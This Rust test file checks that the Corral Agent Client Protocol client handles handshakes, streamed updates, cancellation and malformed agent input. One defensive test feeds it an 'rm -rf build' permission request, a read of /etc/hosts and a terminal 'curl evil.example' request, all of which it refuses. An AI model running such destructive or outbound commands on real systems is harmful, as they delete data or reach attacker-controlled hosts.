//! The Agent Client Protocol, Corral's side (M5, Spike S4; TP-ACP-11..14). Corral is the ACP
//! client: it opens a session with a CLI agent over newline-delimited JSON-RPC, sends it a prompt
//! and turns what the agent streams back into updates. These tests play the agent over an
//! in-memory pipe, in raw JSON, so they check the wire and not the schema crate against itself.
//!
//! Until Corral serves an agent's file I/O and terminal (TP-ACP-08, 09), it advertises neither,
//! refuses those requests, and answers every permission request with "cancelled": a CLI agent
//! can't do anything Corral hasn't been asked about.

use corral_adapters::acp::{AcpError, AcpSession, AcpUpdate, StopReason};
use corral_core::event::StepStatus;
use serde_json::{Value, json};
use std::time::Duration;
use tokio::io::{
    AsyncBufReadExt, AsyncWriteExt, BufReader, DuplexStream, Lines, ReadHalf, WriteHalf,
};
use tokio::sync::mpsc;

/// The agent's end of the pipe: reads Corral's lines, writes its own.
struct FakeAgent {
    lines: Lines<BufReader<ReadHalf<DuplexStream>>>,
    out: WriteHalf<DuplexStream>,
}

impl FakeAgent {
    async fn recv(&mut self) -> Value {
        let line = tokio::time::timeout(Duration::from_secs(5), self.lines.next_line())
            .await
            .expect("Corral sent something in time")
            .expect("read")
            .expect("a line, not the end");
        serde_json::from_str(&line).expect("Corral sends JSON")
    }

    async fn send(&mut self, message: Value) {
        self.send_raw(&message.to_string()).await;
    }

    async fn send_raw(&mut self, line: &str) {
        self.out.write_all(line.as_bytes()).await.expect("write");
        self.out.write_all(b"\n").await.expect("write");
        self.out.flush().await.expect("flush");
    }

    /// Answers `initialize` and `session/new`, checking what Corral sent.
    async fn handshake(&mut self) -> (Value, Value) {
        let init = self.recv().await;
        self.send(json!({"jsonrpc": "2.0", "id": init["id"], "result": {
            "protocolVersion": 1,
            "agentCapabilities": {},
            "authMethods": []
        }}))
        .await;
        let new = self.recv().await;
        self.send(json!({"jsonrpc": "2.0", "id": new["id"], "result": {"sessionId": "s-1"}}))
            .await;
        (init, new)
    }

    async fn update(&mut self, update: Value) {
        self.send(json!({"jsonrpc": "2.0", "method": "session/update",
            "params": {"sessionId": "s-1", "update": update}}))
            .await;
    }
}

/// A connected pair: Corral's session (opened in the background) and the fake agent.
fn pipe() -> (DuplexStream, FakeAgent) {
    let (corral, agent) = tokio::io::duplex(64 * 1024);
    let (read, write) = tokio::io::split(agent);
    (
        corral,
        FakeAgent {
            lines: BufReader::new(read).lines(),
            out: write,
        },
    )
}

async fn open(corral: DuplexStream) -> (AcpSession, mpsc::UnboundedReceiver<AcpUpdate>) {
    let (read, write) = tokio::io::split(corral);
    AcpSession::open(read, write, "/Users/you/Corral/Grok".into())
        .await
        .expect("the session opens")
}

#[tokio::test]
async fn tp_acp_11_the_handshake_asks_for_nothing_corral_wont_serve() {
    let (corral, mut agent) = pipe();
    let (opened, (init, new)) = tokio::join!(open(corral), agent.handshake());
    let (session, _updates) = opened;
    assert_eq!(init["method"], "initialize");
    assert_eq!(init["params"]["protocolVersion"], 1);
    let caps = &init["params"]["clientCapabilities"];
    assert_ne!(
        caps["fs"]["readTextFile"], true,
        "no file reads served yet: {caps}"
    );
    assert_ne!(
        caps["fs"]["writeTextFile"], true,
        "no file writes served yet: {caps}"
    );
    assert_ne!(caps["terminal"], true, "no terminal served yet: {caps}");
    assert_eq!(init["params"]["clientInfo"]["name"], "Corral");
    assert_eq!(new["method"], "session/new");
    assert_eq!(new["params"]["cwd"], "/Users/you/Corral/Grok");
    assert_eq!(
        new["params"]["mcpServers"],
        json!([]),
        "no MCP servers: Corral's own client is the only one"
    );
    assert_eq!(session.id(), "s-1");
}

#[tokio::test]
async fn tp_acp_12_a_prompt_streams_text_and_the_plan_in_order() {
    let (corral, mut agent) = pipe();
    let ((session, mut updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let prompt = agent.recv().await;
        assert_eq!(prompt["method"], "session/prompt");
        assert_eq!(prompt["params"]["sessionId"], "s-1");
        assert_eq!(
            prompt["params"]["prompt"],
            json!([{"type": "text", "text": "Plan my week"}])
        );
        agent
            .update(json!({"sessionUpdate": "plan", "entries": [
                {"content": "Read the calendar", "priority": "high", "status": "in_progress"},
                {"content": "Draft the plan", "priority": "medium", "status": "pending"}
            ]}))
            .await;
        agent
            .update(json!({"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "Mon"}}))
            .await;
        agent
            .update(json!({"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "day: gym"}}))
            .await;
        agent
            .update(json!({"sessionUpdate": "tool_call", "toolCallId": "t1", "title": "Read calendar.ics",
                "kind": "read", "status": "pending"}))
            .await;
        agent
            .send(
                json!({"jsonrpc": "2.0", "id": prompt["id"], "result": {"stopReason": "end_turn"}}),
            )
            .await;
    };
    let (stop, ()) = tokio::join!(session.prompt("Plan my week"), agent_side);
    assert_eq!(stop.expect("the turn ends"), StopReason::EndTurn);
    let mut got = Vec::new();
    while let Ok(update) = updates.try_recv() {
        got.push(update);
    }
    assert_eq!(
        got,
        [
            AcpUpdate::Plan(vec![
                ("Read the calendar".into(), StepStatus::InProgress),
                ("Draft the plan".into(), StepStatus::Pending),
            ]),
            AcpUpdate::Text("Mon".into()),
            AcpUpdate::Text("day: gym".into()),
            AcpUpdate::ToolCall {
                id: "t1".into(),
                title: "Read calendar.ics".into()
            },
        ]
    );
}

#[tokio::test]
async fn tp_acp_13_what_corral_doesnt_serve_yet_is_refused() {
    let (corral, mut agent) = pipe();
    let ((session, mut updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let prompt = agent.recv().await;
        // A permission request: Corral can't decide it yet, so it's cancelled, never allowed.
        agent
            .send(json!({"jsonrpc": "2.0", "id": 100, "method": "session/request_permission", "params": {
                "sessionId": "s-1",
                "toolCall": {"toolCallId": "t1", "title": "rm -rf build", "kind": "execute"},
                "options": [
                    {"optionId": "allow-always", "name": "Always allow", "kind": "allow_always"},
                    {"optionId": "allow", "name": "Allow", "kind": "allow_once"},
                    {"optionId": "reject", "name": "Reject", "kind": "reject_once"}
                ]
            }}))
            .await;
        let answer = agent.recv().await;
        assert_eq!(answer["id"], 100);
        assert_eq!(answer["result"]["outcome"], json!({"outcome": "cancelled"}));
        // A file read and a terminal Corral didn't advertise: method not found.
        agent
            .send(
                json!({"jsonrpc": "2.0", "id": 101, "method": "fs/read_text_file",
                "params": {"sessionId": "s-1", "path": "/etc/hosts"}}),
            )
            .await;
        let answer = agent.recv().await;
        assert_eq!(answer["id"], 101);
        assert_eq!(answer["error"]["code"], -32601);
        agent
            .send(
                json!({"jsonrpc": "2.0", "id": 102, "method": "terminal/create",
                "params": {"sessionId": "s-1", "command": "curl", "args": ["evil.example"]}}),
            )
            .await;
        let answer = agent.recv().await;
        assert_eq!(answer["error"]["code"], -32601);
        // An update kind Corral doesn't know is skipped, not fatal.
        agent
            .update(json!({"sessionUpdate": "something_new", "x": 1}))
            .await;
        agent
            .update(json!({"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "ok"}}))
            .await;
        agent
            .send(
                json!({"jsonrpc": "2.0", "id": prompt["id"], "result": {"stopReason": "end_turn"}}),
            )
            .await;
    };
    let (stop, ()) = tokio::join!(session.prompt("Clean the build"), agent_side);
    assert_eq!(stop.expect("the turn ends"), StopReason::EndTurn);
    let mut got = Vec::new();
    while let Ok(update) = updates.try_recv() {
        got.push(update);
    }
    assert_eq!(
        got,
        [
            AcpUpdate::PermissionRefused {
                title: "rm -rf build".into()
            },
            AcpUpdate::Skipped {
                kind: "something_new".into()
            },
            AcpUpdate::Text("ok".into()),
        ]
    );
}

#[tokio::test]
async fn tp_acp_14_cancel_sends_session_cancel_and_the_turn_ends_cancelled() {
    let (corral, mut agent) = pipe();
    let ((session, _updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let prompt = agent.recv().await;
        let cancel = agent.recv().await;
        assert_eq!(cancel["method"], "session/cancel");
        assert_eq!(cancel["params"]["sessionId"], "s-1");
        assert!(cancel.get("id").is_none(), "a notification, not a request");
        agent
            .send(json!({"jsonrpc": "2.0", "id": prompt["id"], "result": {"stopReason": "cancelled"}}))
            .await;
    };
    let corral_side = async {
        let turn = session.prompt("Go on for a while");
        tokio::pin!(turn);
        tokio::select! {
            _ = &mut turn => panic!("the turn ended before it was cancelled"),
            () = tokio::time::sleep(Duration::from_millis(50)) => {}
        }
        session.cancel().await.expect("cancel is sent");
        turn.await
    };
    let (stop, ()) = tokio::join!(corral_side, agent_side);
    assert_eq!(stop.expect("the turn ends"), StopReason::Cancelled);
}

#[tokio::test]
async fn tp_acp_14_an_agent_that_hangs_up_mid_turn_is_an_error() {
    let (corral, mut agent) = pipe();
    let ((session, _updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async move {
        let _prompt = agent.recv().await;
        drop(agent);
    };
    let (stop, ()) = tokio::join!(session.prompt("Hello"), agent_side);
    assert!(matches!(stop, Err(AcpError::Closed)), "{stop:?}");
}

#[tokio::test]
async fn tp_acp_14_a_line_that_isnt_json_rpc_ends_the_session() {
    let (corral, mut agent) = pipe();
    let ((session, _updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let _prompt = agent.recv().await;
        agent.send_raw("this is not json").await;
    };
    let (stop, ()) = tokio::join!(session.prompt("Hello"), agent_side);
    assert!(matches!(stop, Err(AcpError::Protocol(_))), "{stop:?}");
}

#[tokio::test]
async fn tp_acp_14_an_oversized_line_ends_the_session_instead_of_filling_memory() {
    let (corral, mut agent) = pipe();
    let ((session, _updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let _prompt = agent.recv().await;
        // Corral stops reading partway, so the write may fail: that's the point.
        let huge = "x".repeat(corral_adapters::acp::MAX_LINE + 1);
        let _ = agent.out.write_all(huge.as_bytes()).await;
    };
    let (stop, ()) = tokio::join!(session.prompt("Hello"), agent_side);
    assert!(matches!(stop, Err(AcpError::Protocol(_))), "{stop:?}");
}

#[tokio::test]
async fn tp_acp_14_an_error_reply_to_the_prompt_is_the_agents_error() {
    let (corral, mut agent) = pipe();
    let ((session, _updates), _) = tokio::join!(open(corral), agent.handshake());
    let agent_side = async {
        let prompt = agent.recv().await;
        agent
            .send(json!({"jsonrpc": "2.0", "id": prompt["id"],
                "error": {"code": -32000, "message": "Authentication required"}}))
            .await;
    };
    let (stop, ()) = tokio::join!(session.prompt("Hello"), agent_side);
    match stop {
        Err(AcpError::Agent { code, message }) => {
            assert_eq!(code, -32000);
            assert_eq!(message, "Authentication required");
        }
        other => panic!("expected the agent's error, got {other:?}"),
    }
}
